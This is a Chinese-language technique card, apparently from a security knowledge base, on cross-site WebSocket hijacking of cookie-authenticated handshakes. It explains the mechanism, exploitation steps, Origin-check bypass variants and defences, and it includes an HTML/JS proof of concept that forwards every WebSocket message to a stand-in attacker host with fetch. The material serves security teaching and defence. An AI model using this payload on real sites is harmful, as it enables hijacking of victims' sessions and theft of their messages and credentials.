---
id: web-generic-websocket-cswsh-cookie-handshake-message-exfil
title: 跨站 WebSocket 劫持（CSWSH）：握手仅凭 Cookie 认证且无 CSRF Token/Origin 校验时，攻击页冒用受害者会话双向收发并外带消息
type: scenario
domain: web
path: web/generic/websocket
technique: cross-site-websocket-hijacking-cookie-handshake
aliases:
- CSWSH
- 跨站 WebSocket 劫持
- 跨源 WebSocket 劫持
- Cross-Site WebSocket Hijacking
- WebSocket CSRF
- ws 劫持窃取聊天记录
tags:
- web
- websocket
- cswsh
- csrf
- origin-validation
- cookie
- fetch-exfiltration
- burp-collaborator
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V808
  verified_at: '2026-11-15T09:29:28+08:00'
  notes: 已对照原文核对：握手 GET /chat 仅 Cookie 无 CSRF Token、PoC new WebSocket+READY+fetch no-cors 外带、Collaborator 收取聊天 JSON 均与原文/截图一致；图片9张已读。SameSite/CORS 背景论述为合理补充。PoC 未在本库环境复跑（PortSwigger 靶场演示）。
---

## 一句话结论

WebSocket 握手本质是一个带 Cookie 的 HTTP GET，浏览器不给 WebSocket 做同源策略/CORS 拦截；若服务端只凭会话 Cookie 识别用户、握手不带 CSRF Token 也不校验 `Origin`，攻击者页面就能从任意域建立 `wss://victim/chat` 连接，在受害者会话上下文中接收服务端推送（聊天记录、通知、令牌）并发送任意业务消息。

## 原理

- **握手是 HTTP 请求**：客户端发 `GET` + `Upgrade: websocket` + `Sec-WebSocket-Key`，浏览器按 Cookie 规则自动附带目标域 Cookie，服务端回 `101 Switching Protocols` 后升级为全双工长连接。
- **为什么不等于跨域读响应**：普通 XHR/fetch 受同源策略与 CORS 限制，而 WebSocket 握手不受 CORS 约束——浏览器只会在握手请求里带一个 `Origin` 头，是否拒绝跨站连接完全由服务端逻辑决定。服务端不校验 `Origin` 且不要求不可预测的握手值（CSRF Token）时，攻击页的连接与受害者自己打开的连接在服务端看来等价。
- **与普通 CSRF 的差别**：CSRF 只能“盲发”请求、拿不到响应；被劫持的 WebSocket 是双向通道，攻击页既能发消息触发敏感操作（代为操作），也能读取服务端推送的任意数据（窃取信息），危害面更大。
- **认证载体**：识别用户靠的是握手时自动携带的 Cookie（如 `session=...`），因此攻击发生在受害者已登录且访问攻击页的时刻，攻击者不需要知道会话值。
- **SameSite 边界**：现代浏览器默认把无 SameSite 属性的 Cookie 视为 `Lax`，跨 site 的 WebSocket 握手不会携带 Lax/Strict Cookie；纯外部域攻击通常要求 Cookie 为 `SameSite=None; Secure`（或目标未设置该属性、浏览器仍放行的旧环境）。攻击者能控制与目标同 site 的兄弟子域时，可绕过 Strict/Lax，见关联卡。
- **判定核心**：握手请求里是否存在攻击者不可预测、服务端必须校验的值（CSRF Token：查询参数、自定义请求头或 `Sec-WebSocket-Protocol` 子协议均可承载）以及服务端是否白名单校验 `Origin`。两者皆无即具备 CSWSH 条件。

## 触发条件

- WebSocket 端点（如 `/chat`）用会话 Cookie 认证，握手请求中不包含 CSRF Token 或其他不可预测值。
- 服务端不校验或只做宽松校验（如后缀匹配）`Origin` 头。
- 连接建立后服务端会推送敏感数据（聊天历史、通知、账号信息）或接受敏感操作消息。
- 会话 Cookie 能在跨站握手时被携带（`SameSite=None`，或攻击面位于同站兄弟域）。
- 受害者已登录目标站点并访问攻击者可控页面（利用服务器/钓鱼页/被植入页）。

## 利用步骤

1. 登录目标，用 Burp 抓 WebSocket 握手（Firefox 下配合 BP 代理最容易抓到 `/chat` 握手报文）。
2. 检查握手请求：是否只有 `Cookie: session=...`，有无 `X-CSRF-Token` 类请求头、查询参数 Token 或 `Sec-WebSocket-Protocol` 中的校验值；再看响应是否 `101`。
3. 把握手报文发到 Repeater，去掉 `Origin` 或改成攻击者域重放，确认服务端仍返回 `101` 并推送数据（不校验 Origin）。
4. 在攻击者可控页面放 PoC：`new WebSocket('wss://victim/chat')`，`onopen` 发送协议要求的初始化消息（如 `READY`），`onmessage` 将每条 `event.data` 用 `fetch(url, {method:'POST', mode:'no-cors', body: event.data})` 外带到攻击者服务器/Burp Collaborator。
5. 诱导受害者访问该页；在攻击者侧（Collaborator 轮询）收取外带消息，从中提取聊天记录、凭据、令牌等。
6. 如目标协议支持操作类消息，可进一步以受害者身份发送业务消息（转账、改密等），完成越权操作。

## PoC

```html
<script>
  var ws = new WebSocket('wss://victim.example.com/chat');
  ws.onopen = function () {
    ws.send('READY'); // 按目标协议发送初始化/订阅消息
  };
  ws.onmessage = function (event) {
    // no-cors 简单请求，无需读取响应
    fetch('https://attacker-collaborator.example', {
      method: 'POST',
      mode: 'no-cors',
      body: event.data
    });
  };
</script>
```

在浏览器已登录 `victim.example.com` 的前提下访问托管此页的攻击域，Collaborator 侧应收到包含受害者聊天历史/会话数据的 POST 请求。原文在 PortSwigger 靶场用该脚本窃取聊天记录并取得对方账号凭据；未在本库环境复跑。

## 变体与关联

- **Origin 校验绕过**：服务端若校验 `Origin`，尝试 `null`（沙箱 iframe/`data:`）、目标子域、正则后缀绕过（`victim.example.com.attacker.com`）、大小写/畸形头等。
- **Token 承载点**：有的实现把 CSRF Token 放在 `Sec-WebSocket-Protocol` 子协议字段或首个业务消息里；缺失或可预测同样构成劫持面。
- **同站攻击面**：Cookie 为 Strict/Lax 时，从目标同站兄弟子域发起握手仍带 Cookie，见 [[web-generic-csrf-samesite-strict-bypass-sibling-domain-cswsh]]。
- **仅操作型端点**：不需要读取响应的场景可退化为 WebSocket 版 CSRF，用 `no-cors` 页面直接连上发消息即可。
- **本地服务变体**：监听 127.0.0.1 的 WebSocket 若不校验 Origin，任意网页可跨站连接并冒用/替换本地客户端，见 [[web-generic-websocket-browser-tools-mcp-cswsh-osascript-rce]]。
- **关联**：[[web-generic-websocket-message-tamper-xss-sqli]]（WebSocket 消息篡改测试）；普通 CSRF 基础见 web/generic/csrf 目录卡片。

## 检测与防御

- **握手鉴权**：升级阶段校验 `Origin` 白名单（精确匹配，不用前缀/后缀包含），并校验不可预测的 CSRF Token（握手查询参数、自定义头或子协议），Token 绑定会话且一次性。
- **不以 Cookie 为唯一凭据**：连接建立后按消息校验短期票据/权限；敏感推送要求额外挑战。
- **Cookie 属性**：会话 Cookie 设置 `SameSite=Lax/Strict` 作为纵深防御；确需跨站时用 `SameSite=None; Secure` 并配合 Origin/Token 校验。
- **检测**：服务端日志中出现异常 `Origin` 的 101 升级、握手缺少 Token、同一会话短时间内从不同 Origin 建立连接；WAF/代理侧监控 WebSocket 外带流量。
- **响应**：发现劫持尝试后禁用可疑长连接、强制会话轮换，审计握手头的来源分布。
